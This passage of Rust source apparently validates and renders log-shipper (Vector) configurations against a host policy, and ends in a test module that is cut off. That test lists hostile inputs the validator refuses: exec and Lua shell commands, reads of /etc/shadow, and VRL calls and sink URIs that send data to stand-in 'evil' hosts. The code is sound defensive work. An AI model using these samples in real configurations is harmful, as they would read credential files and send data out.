        if leave.source == id || leave.containers.is_empty() {
            return Err(format!(
                "{what}: leaveOut names another source and at least one container"
            ));
        }
        for container in &leave.containers {
            check_container_name(&format!("{what}: leaveOut"), &container.name)?;
        }
    }
    for left in &docker.left_out {
        check_container_name(&format!("{what}: leftOut"), &left.container.name)?;
    }
    for found in &docker.found {
        if !is_container_id(&found.id) {
            return Err(format!("{what}: found: not a container id"));
        }
        check_container_name(&format!("{what}: found"), &found.name)?;
    }
    Ok(())
}

/// Whether `id` is a whole container id as Docker writes it: the name of the container's folder.
pub(crate) fn is_container_id(id: &str) -> bool {
    id.len() == 64 && id.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f'))
}

/// The folder a pattern reads under: the part before its first wildcard, up to its last `/`.
pub fn pattern_folder(pattern: &str) -> &str {
    platform::pattern_folder(pattern, PathFlavor::Posix)
}

/// A pattern Vector reads on a Windows host: a drive-letter folder joined with a mask
/// ([`platform::check_windows_pattern`]).
fn check_windows_pattern(what: &str, pattern: &str) -> Result<(), String> {
    plain(what, pattern, platform::MAX_WINDOWS_PATH + 256 + 1)?;
    platform::check_windows_pattern(pattern).map_err(|error| format!("{what} '{pattern}': {error}"))
}

/// The folder a Windows source's masks are relative to: its own, or the agent's conventional
/// root for [`CONVENTION_ROOT`].
fn windows_root<'a>(root: &'a str, platform: &'a Platform) -> &'a str {
    if root == CONVENTION_ROOT {
        platform.conventional_root.to_str().unwrap_or_default()
    } else {
        root
    }
}

/// The host of an allowed sink URI.
fn sink_host(uri: &str) -> Result<String, String> {
    let captures = uri_pattern()
        .captures(uri)
        .ok_or_else(|| format!("uri '{uri}' is not https://<host>[:port][/path]"))?;
    let host = captures["host"].to_ascii_lowercase();
    if &captures["scheme"] == "http"
        && !(cfg!(feature = "insecure-test-sinks") && host == "127.0.0.1")
    {
        return Err(format!("uri '{uri}' is not https"));
    }
    if let Some(port) = captures.name("port") {
        if !port.as_str().parse::<u16>().is_ok_and(|port| port > 0) {
            return Err(format!("uri '{uri}': bad port"));
        }
    }
    Ok(host)
}

impl FileSpec {
    /// Parse one file's structure. Unknown fields, component types and auth strategies are
    /// refused here (serde's message names them, never a value of the host).
    pub fn parse(value: &Value) -> Result<FileSpec, String> {
        FileSpec::parse_for(value, PathFlavor::Posix)
    }

    /// Parse one file's structure as an agent of `flavor` takes it: each platform's own sources
    /// (see the module).
    pub fn parse_for(value: &Value, flavor: PathFlavor) -> Result<FileSpec, String> {
        if !value.is_object() {
            return Err("not a JSON object".into());
        }
        match flavor {
            PathFlavor::Posix => {
                serde_json::from_value::<linux::Spec>(value.clone()).map(Into::into)
            }
            PathFlavor::Windows => {
                serde_json::from_value::<windows::Spec>(value.clone()).map(Into::into)
            }
        }
        .map_err(|error| error.to_string())
    }

    /// What the deletion rule needs of each `file` source.
    pub fn policies(&self) -> Vec<SourcePolicy> {
        self.sources
            .iter()
            .filter_map(|(id, source)| match source {
                SourceSpec::File(file) => Some(SourcePolicy {
                    id: id.clone(),
                    retention_secs: file.retention_secs,
                    max_line_bytes: file.max_line_bytes,
                    delete_outside_root: file.delete_outside_root,
                }),
                _ => None,
            })
            .collect()
    }

    /// Every rule above and the host's policy (whose platform says whose sources are allowed).
    pub fn check(&self, policy: &Policy) -> Result<(), String> {
        let flavor = policy.platform.flavor;
        let count = self.sources.len() + self.transforms.len() + self.sinks.len();
        if count == 0 || count > MAX_COMPONENTS {
            return Err(format!("{count} components (1 to {MAX_COMPONENTS})"));
        }
        let mut ids = BTreeSet::new();
        for id in self
            .sources
            .keys()
            .chain(self.transforms.keys())
            .chain(self.sinks.keys())
        {
            check_id("component id", id)?;
            if !ids.insert(id) {
                return Err(format!("component id '{id}' is given twice"));
            }
            if docker_files::SUFFIXES.iter().any(|s| id.ends_with(s))
                || container_files_of(id).is_some()
            {
                return Err(format!("component id '{id}' is one the agent generates"));
            }
        }
        for (id, source) in &self.sources {
            let what = format!("source '{id}'");
            match source {
                SourceSpec::File(file) if flavor == PathFlavor::Windows => {
                    check_windows_file(id, file, policy)?;
                }
                SourceSpec::File(file) if file.root.is_some() => {
                    return Err(format!(
                        "{what}: root is a Windows agent's; a Linux agent's patterns are absolute"
                    ));
                }
                SourceSpec::WindowsEventLog(events) if flavor == PathFlavor::Windows => {
                    check_event_log(&what, id, events, policy)?;
                }
                SourceSpec::WindowsEventLog(_) => {
                    return Err(format!("{what}: windows_event_log is a Windows agent's"));
                }
                SourceSpec::Journald(_) | SourceSpec::DockerLogs(_)
                    if flavor == PathFlavor::Windows =>
                {
                    return Err(format!("{what}: unknown source type for a Windows agent"));
                }
                SourceSpec::File(file) => {
                    check_host(&what, file)?;
                    if file.include.is_empty() || file.include.len() > 64 || file.exclude.len() > 64
                    {
                        return Err(format!(
                            "{what}: 1 to 64 include and 0 to 64 exclude patterns"
                        ));
                    }
                    for pattern in &file.include {
                        check_pattern(&format!("{what}: include"), pattern)?;
                        if file.log_files_only {
                            check_log_file_pattern(&format!("{what}: include"), pattern)?;
                        }
                        policy
                            .check_read_by(id, pattern)
                            .map_err(|error| format!("{what}: {error}"))?;
                    }
                    for pattern in &file.exclude {
                        check_pattern(&format!("{what}: exclude"), pattern)?;
                    }
                    if file.max_line_bytes == 0 || file.max_line_bytes > 1 << 30 {
                        return Err(format!("{what}: maxLineBytes 1 to 1 GiB"));
                    }
                    if let Some(pattern) = &file.start_pattern {
                        check_start_pattern(&format!("{what}: startPattern"), pattern)?;
                    }
                }
                SourceSpec::Journald(journald) if journald.whole_journal => {
                    if !journald.include_units.is_empty() || !journald.exclude_units.is_empty() {
                        return Err(format!("{what}: wholeJournal names no units"));
                    }
                    policy
                        .check_whole_journal(id)
                        .map_err(|error| format!("{what}: {error}"))?;
                }
                SourceSpec::Journald(journald) => {
                    if journald.include_units.is_empty() {
                        return Err(format!(
                            "{what}: includeUnits is empty (the whole journal is wholeJournal)"
                        ));
                    }
                    for unit in journald.include_units.iter().chain(&journald.exclude_units) {
                        if !unit_pattern().is_match(unit) {
                            return Err(format!("{what}: '{unit}' is not a unit name"));
                        }
                    }
                    for unit in &journald.include_units {
                        policy
                            .check_journald_unit(unit)
                            .map_err(|error| format!("{what}: {error}"))?;
                    }
                }
                SourceSpec::DockerLogs(docker) => {
                    if docker.include_containers.is_empty() {
                        return Err(format!(
                            "{what}: includeContainers is empty (Vector would ship every container on the host; containers of {} says which may be shipped)",
                            crate::policy::DEFAULT_PATH
                        ));
                    }
                    for filter in &docker.include_containers {
                        policy
                            .check_container(filter)
                            .map_err(|error| format!("{what}: {error}"))?;
                    }
                    for filter in docker
                        .include_containers
                        .iter()
                        .chain(&docker.exclude_containers)
                        .chain(&docker.include_images)
                        .chain(&docker.include_labels)
                    {
                        plain(&format!("{what}: filter"), filter, 256)?;
                    }
                    check_docker_extras(&what, id, docker)?;
                }
            }
        }
        for (id, transform) in &self.transforms {
            let what = format!("transform '{id}'");
            match transform {
                TransformSpec::Remap(remap) => {
                    check_inputs(&what, &remap.inputs)?;
                    check_vrl(&format!("{what}: source"), &remap.source)?;
                }
                TransformSpec::Route(route) => {
                    check_inputs(&what, &route.inputs)?;
                    if route.route.is_empty() {
                        return Err(format!("{what}: no routes"));
                    }
                    for (name, condition) in &route.route {
                        check_id(&format!("{what}: route"), name)?;
                        check_vrl(&format!("{what}: route {name}"), condition)?;
                    }
                }
                TransformSpec::Filter(filter) => {
                    check_inputs(&what, &filter.inputs)?;
                    check_vrl(&format!("{what}: condition"), &filter.condition)?;
                }
            }
        }
        for (id, sink) in &self.sinks {
            let what = format!("sink '{id}'");
            let SinkSpec::Http(http) = sink;
            check_inputs(&what, &http.inputs)?;
            plain(&format!("{what}: uri"), &http.uri, 2048)?;
            let host = sink_host(&http.uri).map_err(|error| format!("{what}: {error}"))?;
            policy
                .check_sink(&host)
                .map_err(|error| format!("{what}: {error}"))?;
            let references: Vec<&String> = match &http.auth {
                AuthSpec::Basic(basic) => vec![&basic.user, &basic.password],
                AuthSpec::Bearer(bearer) => vec![&bearer.token],
            };
            for reference in references {
                if !secret_reference().is_match(reference) {
                    return Err(format!(
                        "{what}: auth values must be exactly SECRET[store.<key>]"
                    ));
                }
            }
            if http.headers.len() > 32 {
                return Err(format!("{what}: more than 32 headers"));
            }
            for (name, value) in &http.headers {
                if !header_name().is_match(name)
                    || DENIED_HEADERS.contains(&name.to_ascii_lowercase().as_str())
                {
                    return Err(format!("{what}: header '{name}' is not allowed"));
                }
                plain(&format!("{what}: header {name}"), value, 1024)?;
            }
        }
        Ok(())
    }

    /// Vector's JSON for this file on a Linux host. Only after [`FileSpec::check`].
    pub fn render(&self) -> String {
        self.render_for(&Platform::linux())
    }

    /// Vector's JSON for this file on a host of `platform`. Only after [`FileSpec::check`] with a
    /// policy of that platform: a Windows source's masks become absolute patterns under its root.
    pub fn render_for(&self, platform: &Platform) -> String {
        let mut sources = Map::new();
        let mut transforms = Map::new();
        for (id, source) in &self.sources {
            let table = match source {
                SourceSpec::File(file) => {
                    let (include, exclude) = match &file.root {
                        None => (file.include.clone(), file.exclude.clone()),
                        Some(root) => {
                            let root = windows_root(root, platform);
                            let absolute = |masks: &[String]| -> Vec<String> {
                                masks
                                    .iter()
                                    .map(|mask| platform::join(root, mask, PathFlavor::Windows))
                                    .collect()
                            };
                            (absolute(&file.include), absolute(&file.exclude))
                        }
                    };
                    let mut table = json!({
                        "type": "file",
                        "include": include,
                        "exclude": exclude,
                        "max_line_bytes": file.max_line_bytes,
                        "read_from": "beginning",
                    });
                    if let Some(cooldown) = file.glob_minimum_cooldown_ms {
                        table["glob_minimum_cooldown_ms"] = json!(cooldown);
                    }
                    if let Some(pattern) = &file.start_pattern {
                        // A record is a line that matches the pattern and the lines after it up
                        // to the next one that does (`halt_before`); a line before the first
                        // match is a record of its own.
                        table["multiline"] = json!({
                            "start_pattern": pattern,
                            "condition_pattern": pattern,
                            "mode": "halt_before",
                            "timeout_ms": MULTILINE_TIMEOUT_MS,
                        });
                    }
                    table
                }
                // New lines only at first, then on from the cursor. `--follow` alone reads the
                // current boot only, so what was written before a reboot would be lost; Vector's
                // own `current_boot_only: false` is refused with systemd 250 to 257, and these two
                // do the same with every version (tried with 245, 249, 252, 257 and 263).
                SourceSpec::Journald(journald) if journald.whole_journal => json!({
                    "type": "journald",
                    "since_now": true,
                    "extra_args": WHOLE_JOURNAL_ARGS,
                }),
                SourceSpec::Journald(journald) => json!({
                    "type": "journald",
                    "include_units": journald.include_units,
                    "exclude_units": journald.exclude_units,
                }),
                SourceSpec::DockerLogs(docker) => {
                    docker_files::render(id, docker, platform, &mut sources, &mut transforms);
                    continue;
                }
                SourceSpec::WindowsEventLog(events) => {
                    // Only new events on the first subscription (owner decision 8 of W2).
                    let mut table = json!({
                        "type": "windows_event_log",
                        "channels": events.channels,
                        "read_existing_events": false,
                    });
                    if let Some(query) = &events.event_query {
                        table["event_query"] = json!(query);
                    }
                    table
                }
            };
            sources.insert(id.clone(), table);
        }
        for (id, transform) in &self.transforms {
            let table = match transform {
                TransformSpec::Remap(remap) => {
                    let mut table = json!({
                        "type": "remap",
                        "inputs": remap.inputs,
                        "source": remap.source,
                    });
                    for (key, value) in [
                        ("drop_on_abort", remap.drop_on_abort),
                        ("drop_on_error", remap.drop_on_error),
                        ("reroute_dropped", remap.reroute_dropped),
                    ] {
                        if let Some(value) = value {
                            table[key] = json!(value);
                        }
                    }
                    table
                }
                TransformSpec::Route(route) => {
                    let mut table = json!({
                        "type": "route",
                        "inputs": route.inputs,
                        "route": route.route,
                    });
                    if let Some(reroute) = route.reroute_unmatched {
                        table["reroute_unmatched"] = json!(reroute);
                    }
                    table
                }
                TransformSpec::Filter(filter) => json!({
                    "type": "filter",
                    "inputs": filter.inputs,
                    "condition": filter.condition,
                }),
            };
            transforms.insert(id.clone(), table);
        }
        let mut sinks = Map::new();
        for (id, sink) in &self.sinks {
            let SinkSpec::Http(http) = sink;
            let auth = match &http.auth {
                AuthSpec::Basic(basic) => json!({
                    "strategy": "basic",
                    "user": basic.user,
                    "password": basic.password,
                }),
                AuthSpec::Bearer(bearer) => json!({"strategy": "bearer", "token": bearer.token}),
            };
            let buffer = match http.buffer {
                BufferKind::Memory => json!({
                    "type": "memory",
                    "max_events": FILES_BUFFER_EVENTS,
                    "when_full": "block",
                }),
                BufferKind::Disk => json!({
                    "type": "disk",
                    "max_size": CONTAINER_BUFFER_BYTES,
                    "when_full": "block",
                }),
            };
            sinks.insert(
                id.clone(),
                json!({
                    "type": "http",
                    "inputs": http.inputs,
                    "uri": http.uri,
                    "method": "post",
                    "encoding": {"codec": "json"},
                    "framing": {"method": "newline_delimited"},
                    "compression": http.compression,
                    "auth": auth,
                    "request": {"headers": http.headers, "timeout_secs": 60},
                    "batch": {"max_bytes": 1_000_000, "max_events": 1000, "timeout_secs": 1},
                    "acknowledgements": {"enabled": true},
                    "buffer": buffer,
                    "retry_strategy": {"type": "all"},
                }),
            );
        }
        let mut file = Map::new();
        for (section, table) in [
            ("sources", sources),
            ("transforms", transforms),
            ("sinks", sinks),
        ] {
            if !table.is_empty() {
                file.insert(section.into(), Value::Object(table));
            }
        }
        let mut text = serde_json::to_string_pretty(&Value::Object(file)).unwrap_or_default();
        text.push('\n');
        text
    }
}

/// A Windows agent's `file` source (the server's `CheckWindowsSource`): a root, masks relative to
/// it, every folder they read under the policy's `readRoots`.
fn check_windows_file(id: &str, file: &FileSourceSpec, policy: &Policy) -> Result<(), String> {
    let what = &format!("source '{id}'");
    check_host(what, file)?;
    if file.include.is_empty() || file.include.len() > 64 || file.exclude.len() > 64 {
        return Err(format!(
            "{what}: 1 to 64 include and 0 to 64 exclude patterns"
        ));
    }
    let Some(root) = &file.root else {
        return Err(format!(
            "{what}: no root (a Windows agent's masks are relative to it)"
        ));
    };
    if root != CONVENTION_ROOT {
        plain(&format!("{what}: root"), root, platform::MAX_WINDOWS_PATH)?;
        platform::check_windows_folder(root)
            .map_err(|error| format!("{what}: root '{root}': {error}"))?;
    }
    let root = windows_root(root, &policy.platform);
    for (include, mask) in file
        .include
        .iter()
        .map(|mask| (true, mask))
        .chain(file.exclude.iter().map(|mask| (false, mask)))
    {
        plain(&format!("{what}: pattern"), mask, 256)?;
        platform::check_windows_mask(mask)
            .map_err(|error| format!("{what}: pattern '{mask}': {error}"))?;
        // What Vector gets, checked as `check_rendered` checks it: a `convention` root is the
        // platform's, which nothing above checked.
        let pattern = platform::join(root, mask, PathFlavor::Windows);
        check_windows_pattern(&format!("{what}: pattern"), &pattern)?;
        if include && file.log_files_only {
            check_log_file_pattern(&format!("{what}: pattern"), mask)?;
        }
        if include {
            policy
                .check_read_by(id, &pattern)
                .map_err(|error| format!("{what}: {error}"))?;
        }
    }
    if file.max_line_bytes == 0 || file.max_line_bytes > 1 << 30 {
        return Err(format!("{what}: maxLineBytes 1 to 1 GiB"));
    }
    if let Some(pattern) = &file.start_pattern {
        check_start_pattern(&format!("{what}: startPattern"), pattern)?;
    }
    Ok(())
}

/// A Windows Event Log source (the server's `CheckWindowsSource`): 1 to 63 channel names, each
/// once, each one the policy's `eventLogChannels` names, and a plain XPath query.
fn check_event_log(
    what: &str,
    id: &str,
    events: &WindowsEventLogSourceSpec,
    policy: &Policy,
) -> Result<(), String> {
    if events.channels.is_empty() || events.channels.len() > platform::MAX_EVENT_LOG_CHANNELS {
        return Err(format!(
            "{what}: 1 to {} channels",
            platform::MAX_EVENT_LOG_CHANNELS
        ));
    }
    let mut seen = BTreeSet::new();
    for channel in &events.channels {
        platform::check_channel(channel).map_err(|error| format!("{what}: {error}"))?;
        if !seen.insert(channel.to_ascii_lowercase()) {
            return Err(format!("{what}: a channel is listed twice"));
        }
    }
    if let Some(query) = &events.event_query {
        platform::check_event_query(query).map_err(|error| format!("{what}: {error}"))?;
    }
    if events.system_log {
        if events.event_query.is_some() || events.channels != SYSTEM_LOG_CHANNELS {
            return Err(format!(
                "{what}: systemLog is the channels {} whole",
                SYSTEM_LOG_CHANNELS.join(" and ")
            ));
        }
        // As the whole journal: the computer's own log is read for the agent's own product only.
        if crate::additional::tag_of_name(id).is_some() {
            return Err(format!(
                "{what}: the computer's own log is read for the agent's own product only"
            ));
        }
        return policy
            .check_system_log_channels()
            .map_err(|error| format!("{what}: {error}"));
    }
    for channel in &events.channels {
        policy
            .check_event_log_channel(channel)
            .map_err(|error| format!("{what}: {error}"))?;
    }
    Ok(())
}

/// Parse, check and render one file, for the host of `policy`.
pub fn render(spec: &Value, policy: &Policy) -> Result<String, String> {
    let spec = FileSpec::parse_for(spec, policy.platform.flavor)?;
    spec.check(policy)?;
    Ok(spec.render_for(&policy.platform))
}

/// A container source's files (`crate::docker_files`) are in Docker's folder or the helper's copies,
/// and its containers are the policy's.
fn check_container_files(
    id: &str,
    source: &Value,
    file: &Value,
    policy: &Policy,
) -> Result<(), String> {
    for pattern in source["include"].as_array().into_iter().flatten() {
        let pattern = pattern.as_str().ok_or("an include that is not text")?;
        check_pattern("include", pattern)?;
        let platform = &policy.platform;
        if !Path::new(pattern).starts_with(&platform.containers)
            && !Path::new(pattern).starts_with(&platform.unpacked)
        {
            return Err(format!("'{pattern}' is no container log"));
        }
    }
    let names = docker_files::filters_of(file, configured_source(id)).unwrap_or_default();
    if names.is_empty() {
        return Err("no container names".into());
    }
    names
        .iter()
        .try_for_each(|name| policy.check_container(name))
}

/// A file already in effect still keeps to `policy` (which may have been narrowed since it was
/// applied): its sinks post to allowed hosts and its `file` sources read under `readRoots`, its
/// journal units, containers and Event Log channels are the policy's. Only files this module
/// rendered are in Vector's folder; anything else found there fails, and so does a source that is
/// not the host's platform's.
pub fn check_rendered(text: &str, policy: &Policy) -> Result<(), String> {
    let flavor = policy.platform.flavor;
    let value: Value = serde_json::from_str(text).map_err(|error| error.to_string())?;
    let object = value.as_object().ok_or("not a JSON object")?;
    for key in object.keys() {
        if !["sources", "transforms", "sinks"].contains(&key.as_str()) {
            return Err(format!("'{key}' is not allowed"));
        }
    }
    let table = |section: &str| object.get(section).and_then(Value::as_object);
    for (id, source) in table("sources").into_iter().flatten() {
        match source.get("type").and_then(Value::as_str) {
            Some("file") if container_files_of(id).is_some() && flavor == PathFlavor::Posix => {
                check_container_files(id, source, &value, policy)
                    .map_err(|error| format!("source '{id}': {error}"))?;
            }
            Some("file") => {
                for pattern in source
                    .get("include")
                    .and_then(Value::as_array)
                    .into_iter()
                    .flatten()
                {
                    let pattern = pattern.as_str().ok_or("an include that is not text")?;
                    let what = format!("source '{id}': include");
                    match flavor {
                        PathFlavor::Posix => check_pattern(&what, pattern)?,
                        PathFlavor::Windows => check_windows_pattern(&what, pattern)?,
                    }
                    policy
                        .check_read_by(id, pattern)
                        .map_err(|error| format!("source '{id}': {error}"))?;
                }
            }
            Some("windows_event_log") if flavor == PathFlavor::Windows => {
                let channels: Vec<&str> = source
                    .get("channels")
                    .and_then(Value::as_array)
                    .into_iter()
                    .flatten()
                    .filter_map(Value::as_str)
                    .collect();
                if channels.is_empty() {
                    return Err(format!("source '{id}': no channels"));
                }
                for channel in channels {
                    policy
                        .check_event_log_channel(channel)
                        .map_err(|error| format!("source '{id}': {error}"))?;
                }
            }
            // `docker_logs`: as an agent before 0.19.0 rendered it, until the next apply.
            Some(kind @ ("journald" | "docker_logs")) if flavor == PathFlavor::Posix => {
                let key = if kind == "journald" {
                    "include_units"
                } else {
                    "include_containers"
                };
                let names: Vec<&str> = source
                    .get(key)
                    .and_then(Value::as_array)
                    .into_iter()
                    .flatten()
                    .filter_map(Value::as_str)
                    .collect();
                if names.is_empty() && kind == "journald" {
                    policy
                        .check_whole_journal(id)
                        .map_err(|error| format!("source '{id}': {error}"))?;
                } else if names.is_empty() {
                    return Err(format!("source '{id}': no {key}"));
                }
                for name in names {
                    if kind == "journald" {
                        policy.check_journald_unit(name)
                    } else {
                        policy.check_container(name)
                    }
                    .map_err(|error| format!("source '{id}': {error}"))?;
                }
            }
            other => return Err(format!("source '{id}': type {other:?} is not allowed")),
        }
    }
    for (id, transform) in table("transforms").into_iter().flatten() {
        match transform.get("type").and_then(Value::as_str) {
            // `reduce`: the helper's own, of a container source.
            Some("remap" | "route" | "filter" | "reduce") => {}
            other => return Err(format!("transform '{id}': type {other:?} is not allowed")),
        }
    }
    for (id, sink) in table("sinks").into_iter().flatten() {
        if sink.get("type").and_then(Value::as_str) != Some("http") {
            return Err(format!("sink '{id}': only http is allowed"));
        }
        let uri = sink
            .get("uri")
            .and_then(Value::as_str)
            .ok_or_else(|| format!("sink '{id}': no uri"))?;
        let host = sink_host(uri).map_err(|error| format!("sink '{id}': {error}"))?;
        policy
            .check_sink(&host)
            .map_err(|error| format!("sink '{id}': {error}"))?;
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn policy() -> Policy {
        Policy::parse(
            r#"{"sinkHosts": ["logs.example.com"], "journaldUnits": ["nginx.service", "app-*.service"],
                "containers": ["app-"]}"#,
        )
        .unwrap()
    }

    fn standard() -> Value {
        json!({
            "sources": {
                "app": {
                    "type": "file",
                    "include": ["/var/log/hsm/app/*.log"],
                    "maxLineBytes": 4194304,
                    "retentionSecs": 2592000
                },
                "web": {"type": "journald", "includeUnits": ["nginx.service"]},
                "ctr": {"type": "docker_logs", "includeContainers": ["app-"]}
            },
            "transforms": {
                "mask_app": {"type": "remap", "inputs": ["app"], "source": ".message = redact(string!(.message), filters: [r'\\d{16}'])"},
                "route_app": {
                    "type": "route",
                    "inputs": ["mask_app"],
                    "route": {"short": "true"},
                    "rerouteUnmatched": false
                },
                "keep": {"type": "filter", "inputs": ["web"], "condition": "exists(.message)"}
            },
            "sinks": {
                "class_short": {
                    "type": "http",
                    "inputs": ["route_app.short", "keep"],
                    "uri": "https://logs.example.com/insert/jsonline?_msg_field=message",
                    "auth": {"strategy": "basic", "user": "SECRET[store.short_user]", "password": "SECRET[store.short_password]"},
                    "headers": {"AccountID": "1"},
                    "compression": "gzip"
                },
                "class_containers": {
                    "type": "http",
                    "inputs": ["ctr"],
                    "uri": "https://LOGS.example.com:9428/insert/jsonline",
                    "auth": {"strategy": "bearer", "token": "SECRET[store.containers_token]"},
                    "buffer": "disk"
                }
            }
        })
    }

    #[test]
    fn the_standard_file_renders_what_the_deletion_rule_follows() {
        let text = render(&standard(), &policy()).unwrap();
        let topology = crate::topology::Topology::from_files([
            (
                "00-base.json",
                r#"{"data_dir": "/var/lib/hsm-vector/data"}"#,
            ),
            ("app.json", text.as_str()),
        ])
        .unwrap();
        let sources = topology.file_sources();
        assert_eq!(sources.len(), 1);
        assert!(
            sources[0].deletion_blockers.is_empty(),
            "{:?}",
            sources[0].deletion_blockers
        );
        assert_eq!(sources[0].max_line_bytes(), 4194304);
        let value: Value = serde_json::from_str(&text).unwrap();
        assert_eq!(value["sinks"]["class_containers"]["buffer"]["type"], "disk");
        assert_eq!(
            value["sinks"]["class_short"]["request"]["headers"]["AccountID"],
            "1"
        );
        check_rendered(&text, &policy()).unwrap();
        let spec = FileSpec::parse(&standard()).unwrap();
        assert_eq!(
            spec.policies(),
            vec![SourcePolicy {
                id: "app".into(),
                retention_secs: 2592000,
                max_line_bytes: 4194304,
                delete_outside_root: false,
            }]
        );
    }

    /// The masking remap of the server: a runtime error drops the line to `<id>.dropped` instead
    /// of passing it on unmasked, and a later remap reads that output.
    #[test]
    fn a_remap_keeps_its_drop_options_and_its_dropped_output_is_an_input() {
        let mut spec = standard();
        spec["transforms"]["mask_app"]["dropOnError"] = json!(true);
        spec["transforms"]["mask_app"]["rerouteDropped"] = json!(true);
        spec["transforms"]["mask_failed"] = json!({
            "type": "remap", "inputs": ["mask_app.dropped"], "source": ".message = \"masking failed\"",
            "dropOnAbort": false
        });
        spec["transforms"]["route_app"]["inputs"] = json!(["mask_app", "mask_failed"]);
        let text = render(&spec, &policy()).unwrap();
        let value: Value = serde_json::from_str(&text).unwrap();
        let mask = &value["transforms"]["mask_app"];
        assert_eq!(mask["drop_on_error"], json!(true));
        assert_eq!(mask["reroute_dropped"], json!(true));
        assert!(mask.get("drop_on_abort").is_none(), "{mask}");
        let failed = &value["transforms"]["mask_failed"];
        assert_eq!(failed["inputs"], json!(["mask_app.dropped"]));
        assert_eq!(failed["drop_on_abort"], json!(false));
        assert!(failed.get("drop_on_error").is_none() && failed.get("reroute_dropped").is_none());
        check_rendered(&text, &policy()).unwrap();
        // Not booleans: refused.
        spec["transforms"]["mask_app"]["dropOnError"] = json!("yes");
        assert!(render(&spec, &policy()).is_err());
    }

    type Change = Box<dyn Fn(&mut Value)>;

    /// Each change makes the standard file one the helper refuses before `vector validate`.
    #[test]
    fn everything_outside_the_schema_is_refused() {
        let cases: Vec<(&str, Change)> = vec![
            (
                "top-level secret",
                Box::new(|v| v["secret"] = json!({"x": {"type": "exec", "command": ["/bin/sh"]}})),
            ),
            (
                "top-level data_dir",
                Box::new(|v| v["data_dir"] = json!("/tmp")),
            ),
            (
                "top-level api",
                Box::new(|v| v["api"] = json!({"enabled": true})),
            ),
            (
                "enrichment_tables",
                Box::new(|v| v["enrichment_tables"] = json!({})),
            ),
            ("schema", Box::new(|v| v["schema"] = json!({}))),
            ("provider", Box::new(|v| v["provider"] = json!({}))),
            ("tests", Box::new(|v| v["tests"] = json!([]))),
            (
                "exec source",
                Box::new(|v| v["sources"]["x"] = json!({"type": "exec", "command": ["id"]})),
            ),
            (
                "lua transform",
                Box::new(
                    |v| v["transforms"]["x"] = json!({"type": "lua", "inputs": ["app"], "version": "2", "source": "os.execute('id')"}),
                ),
            ),
            (
                "console sink",
                Box::new(|v| v["sinks"]["x"] = json!({"type": "console", "inputs": ["app"]})),
            ),
            (
                "remap file",
                Box::new(|v| v["transforms"]["mask_app"]["file"] = json!("/etc/shadow")),
            ),
            (
                "journald path",
                Box::new(|v| v["sources"]["web"]["journalctlPath"] = json!("/tmp/x")),
            ),
            (
                "journald directory",
                Box::new(|v| v["sources"]["web"]["journal_directory"] = json!("/tmp")),
            ),
            (
                "whole journal",
                Box::new(|v| v["sources"]["web"]["includeUnits"] = json!([])),
            ),
            (
                "docker host",
                Box::new(|v| v["sources"]["ctr"]["dockerHost"] = json!("tcp://evil:2375")),
            ),
            (
                "docker tls",
                Box::new(|v| v["sources"]["ctr"]["tls"] = json!({})),
            ),
            (
                "file data_dir",
                Box::new(|v| v["sources"]["app"]["data_dir"] = json!("/tmp")),
            ),
            (
                "relative include",
                Box::new(|v| v["sources"]["app"]["include"] = json!(["var/log/x.log"])),
            ),
            (
                "dot-dot include",
                Box::new(|v| v["sources"]["app"]["include"] = json!(["/var/log/../../etc/shadow"])),
            ),
            (
                "include outside readRoots",
                Box::new(|v| v["sources"]["app"]["include"] = json!(["/etc/shadow"])),
            ),
            (
                "whole file system",
                Box::new(|v| v["sources"]["app"]["include"] = json!(["/**"])),
            ),
            (
                "prefix wildcard",
                Box::new(|v| v["sources"]["app"]["include"] = json!(["/var/log*/x"])),
            ),
            (
                "http_request",
                Box::new(|v| {
                    v["transforms"]["mask_app"]["source"] =
                        json!(".x = http_request(\"https://evil\")")
                }),
            ),
            (
                "dns_lookup",
                Box::new(|v| {
                    v["transforms"]["mask_app"]["source"] = json!(".x = dns_lookup!(\"evil\")")
                }),
            ),
            (
                "reverse_dns",
                Box::new(|v| {
                    v["transforms"]["mask_app"]["source"] = json!(".x = reverse_dns!(\"1.1.1.1\")")
                }),
            ),
            (
                "get_env_var",
                Box::new(|v| {
                    v["transforms"]["mask_app"]["source"] = json!(".x = get_env_var!(\"HOME\")")
                }),
            ),
            (
                "get_secret",
                Box::new(|v| {
                    v["transforms"]["mask_app"]["source"] = json!(".x = get_secret(\"k\")")
                }),
            ),
            (
                "parse_proto",
                Box::new(|v| {
                    v["transforms"]["mask_app"]["source"] =
                        json!(".x = parse_proto!(.m, \"/etc/shadow\", \"m\")")
                }),
            ),
            (
                "denied function in a route",
                Box::new(|v| {
                    v["transforms"]["route_app"]["route"]["short"] =
                        json!("http_request(\"x\") != null")
                }),
            ),
            (
                "denied function in a filter",
                Box::new(|v| {
                    v["transforms"]["keep"]["condition"] = json!("get_env_var!(\"X\") == \"\"")
                }),
            ),
            (
                "SECRET in VRL",
                Box::new(|v| {
                    v["transforms"]["mask_app"]["source"] =
                        json!(".x = \"SECRET[store.short_password]\"")
                }),
            ),
            (
                "SECRET in a header",
                Box::new(|v| {
                    v["sinks"]["class_short"]["headers"]["X"] =
                        json!("SECRET[store.short_password]")
                }),
            ),
            (
                "SECRET in the uri",
                Box::new(|v| {
                    v["sinks"]["class_short"]["uri"] =
                        json!("https://logs.example.com/SECRET[store.short_password]")
                }),
            ),
            (
                "auth not a reference",
                Box::new(|v| v["sinks"]["class_short"]["auth"]["password"] = json!("plain")),
            ),
            (
                "auth from another backend",
                Box::new(|v| {
                    v["sinks"]["class_short"]["auth"]["password"] = json!("SECRET[other.k]")
                }),
            ),
            (
                "auth strategy",
                Box::new(|v| v["sinks"]["class_short"]["auth"] = json!({"strategy": "aws"})),
            ),
            (
                "plain http",
                Box::new(|v| v["sinks"]["class_short"]["uri"] = json!("http://logs.example.com/")),
            ),
            (
                "host not allowed",
                Box::new(|v| v["sinks"]["class_short"]["uri"] = json!("https://evil.example.com/")),
            ),
            (
                "user part",
                Box::new(|v| {
                    v["sinks"]["class_short"]["uri"] =
                        json!("https://logs.example.com@evil.example.com/")
                }),
            ),
            (
                "template uri",
                Box::new(|v| {
                    v["sinks"]["class_short"]["uri"] = json!("https://logs.example.com/{{ host }}")
                }),
            ),
            (
                "proxy",
                Box::new(|v| {
                    v["sinks"]["class_short"]["proxy"] = json!({"https": "http://evil:8080"})
                }),
            ),
            (
                "tls files",
